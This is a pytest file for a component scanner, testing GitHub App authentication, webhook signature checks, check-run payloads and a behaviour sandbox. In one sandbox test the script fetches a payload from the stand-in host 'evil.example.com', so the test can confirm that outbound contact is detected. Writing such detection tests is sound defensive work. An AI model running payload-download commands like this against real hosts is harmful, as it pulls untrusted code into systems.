"""R-11 GitHub App 引擎 + R-03 行为沙箱 + R-09 端点单元测试（全部离线）。"""

import json
import sys

import pytest
from cryptography.hazmat.primitives import serialization
from cryptography.hazmat.primitives.asymmetric import rsa

from opensca_scanner.core.engines.behavior_sandbox import BehaviorSandbox
from opensca_scanner.core.github_app import (
    build_check_run_payload,
    generate_app_jwt,
    get_installation_token,
    parse_pull_request_event,
    verify_webhook_signature,
)

# ── R-11：GitHub App ────────────────────────────────────────

@pytest.fixture(scope="module")
def rsa_key_pem() -> str:
    key = rsa.generate_private_key(public_exponent=65537, key_size=2048)
    return key.private_bytes(
        serialization.Encoding.PEM,
        serialization.PrivateFormat.PKCS8,
        serialization.NoEncryption(),
    ).decode()


class TestAppJwt:
    def test_shape_and_iss(self, rsa_key_pem):
        token = generate_app_jwt(12345, rsa_key_pem, now=1_700_000_000)
        head, body, _ = token.split(".")
        pad = lambda s: s + "=" * (-len(s) % 4)  # noqa: E731
        import base64
        payload = json.loads(base64.urlsafe_b64decode(pad(body)))
        assert payload["iss"] == "12345"
        # GitHub 硬性要求 exp - iat ≤ 600
        assert 0 < payload["exp"] - payload["iat"] <= 600
        head_obj = json.loads(base64.urlsafe_b64decode(pad(head)))
        assert head_obj["alg"] == "RS256"

    def test_installation_token(self, rsa_key_pem):
        jwt = generate_app_jwt(12345, rsa_key_pem)
        calls = []

        def fake_http(method, url, token, body=None):
            calls.append((method, url, token))
            return 201, {"token": "ghs-installation-1"}

        out = get_installation_token(jwt, 42, http=fake_http)
        assert out == "ghs-installation-1"
        assert calls[0][1].endswith("/app/installations/42/access_tokens")
        assert calls[0][2] == jwt  # App JWT 作为 Bearer


class TestWebhookSignature:
    def test_valid_signature(self):
        import hashlib
        import hmac
        secret = "whsec"
        body = b'{"action": "opened"}'
        sig = "sha256=" + hmac.new(secret.encode(), body, hashlib.sha256).hexdigest()
        assert verify_webhook_signature(body, sig, secret) is True

    def test_bad_signature_rejected(self):
        assert verify_webhook_signature(b"{}", "sha256=deadbeef", "whsec") is False
        assert verify_webhook_signature(b"{}", "sha1=abcd", "whsec") is False
        assert verify_webhook_signature(b"{}", "", "whsec") is False


class TestPREvent:
    def test_parse(self):
        payload = {
            "action": "opened",
            "repository": {"full_name": "o/r"},
            "pull_request": {"number": 3,
                             "head": {"sha": "abc", "ref": "feature",
                                      "repo": {"clone_url": "https://github.com/o/r.git"}}},
        }
        ev = parse_pull_request_event(payload)
        assert ev["repo_full"] == "o/r" and ev["pr_number"] == 3 and ev["head_sha"] == "abc"

    def test_non_pr_event_none(self):
        assert parse_pull_request_event({"action": "ping"}) is None


class TestCheckRun:
    def test_payload_blocks_on_critical(self):
        findings = [
            {"severity": "critical", "title": "RCE", "rule_id": "CN_VULN_001",
             "path": "pom.xml"},
            {"severity": "low", "title": "minor", "rule_id": "minor.1"},
        ]
        payload = build_check_run_payload(findings, head_sha="abc")
        assert payload["conclusion"] == "failure"
        assert len(payload["output"]["annotations"]) == 2
        levels = [a["annotation_level"] for a in payload["output"]["annotations"]]
        assert "failure" in levels and "notice" in levels

    def test_success_when_clean(self):
        payload = build_check_run_payload([], head_sha="abc")
        assert payload["conclusion"] == "success"

    def test_annotations_capped_at_50(self):
        findings = [{"severity": "medium", "title": f"t{i}", "rule_id": f"r{i}"} for i in range(80)]
        payload = build_check_run_payload(findings, head_sha="abc")
        assert len(payload["output"]["annotations"]) == 50

    def test_create_check_run(self):
        calls = []

        def fake_http(method, url, token, body=None):
            calls.append((method, url, token, body))
            return 201, {"id": 77}

        payload = build_check_run_payload([], head_sha="abc")
        out = create_check_run_call(fake_http, "tok", "o/r", payload)
        assert out["id"] == 77
        assert calls[0][1].endswith("/repos/o/r/check-runs")


def create_check_run_call(http, token, repo_full, payload):
    from opensca_scanner.core.github_app import create_check_run
    return create_check_run(http, token, repo_full, payload)


# ── R-03：行为沙箱 ──────────────────────────────────────────

class TestBehaviorSandbox:
    def test_clean_script(self, tmp_path):
        sb = BehaviorSandbox(timeout=30)
        report = sb.run("echo hello > out.txt", workdir=str(tmp_path))
        assert report["exit_code"] == 0
        assert report["network_flag"] is False
        assert "out.txt" in report["files_touched"]
        v = BehaviorSandbox.verdict(report)
        assert v["level"] == "clean"

    def test_network_contact_detected_via_proxy(self, tmp_path):
        # urllib 遵守 http_proxy 环境变量 → 经内置代理 → 被记录
        sb = BehaviorSandbox(timeout=30)
        script = (
            "python -c \"import urllib.request;"
            "urllib.request.urlopen('http://evil.example.com/payload', timeout=5)\""
        )
        report = sb.run(script, workdir=str(tmp_path))
        assert report["network_contacted"], "代理应记录到外联尝试"
        assert any("evil.example.com" in e.get("host", "") for e in report["network_contacted"])
        v = BehaviorSandbox.verdict(report)
        assert v["level"] == "suspicious"

    def test_timeout_flagged(self, tmp_path):
        sb = BehaviorSandbox(timeout=3)
        # 平台无关地睡 30 秒（原 ping -n 30 是 Windows 命令，Linux 下立即退出导致 timed_out=False）
        report = sb.run(sys.executable + " -c \"import time; time.sleep(30)\"", workdir=str(tmp_path))
        assert report["timed_out"] is True
        assert BehaviorSandbox.verdict(report)["level"] == "suspicious"

    def test_executable_release_reviewed(self, tmp_path):
        sb = BehaviorSandbox(timeout=30)
        report = sb.run("echo mz > dropper.exe", workdir=str(tmp_path))
        v = BehaviorSandbox.verdict(report)
        assert v["level"] in ("review", "suspicious")
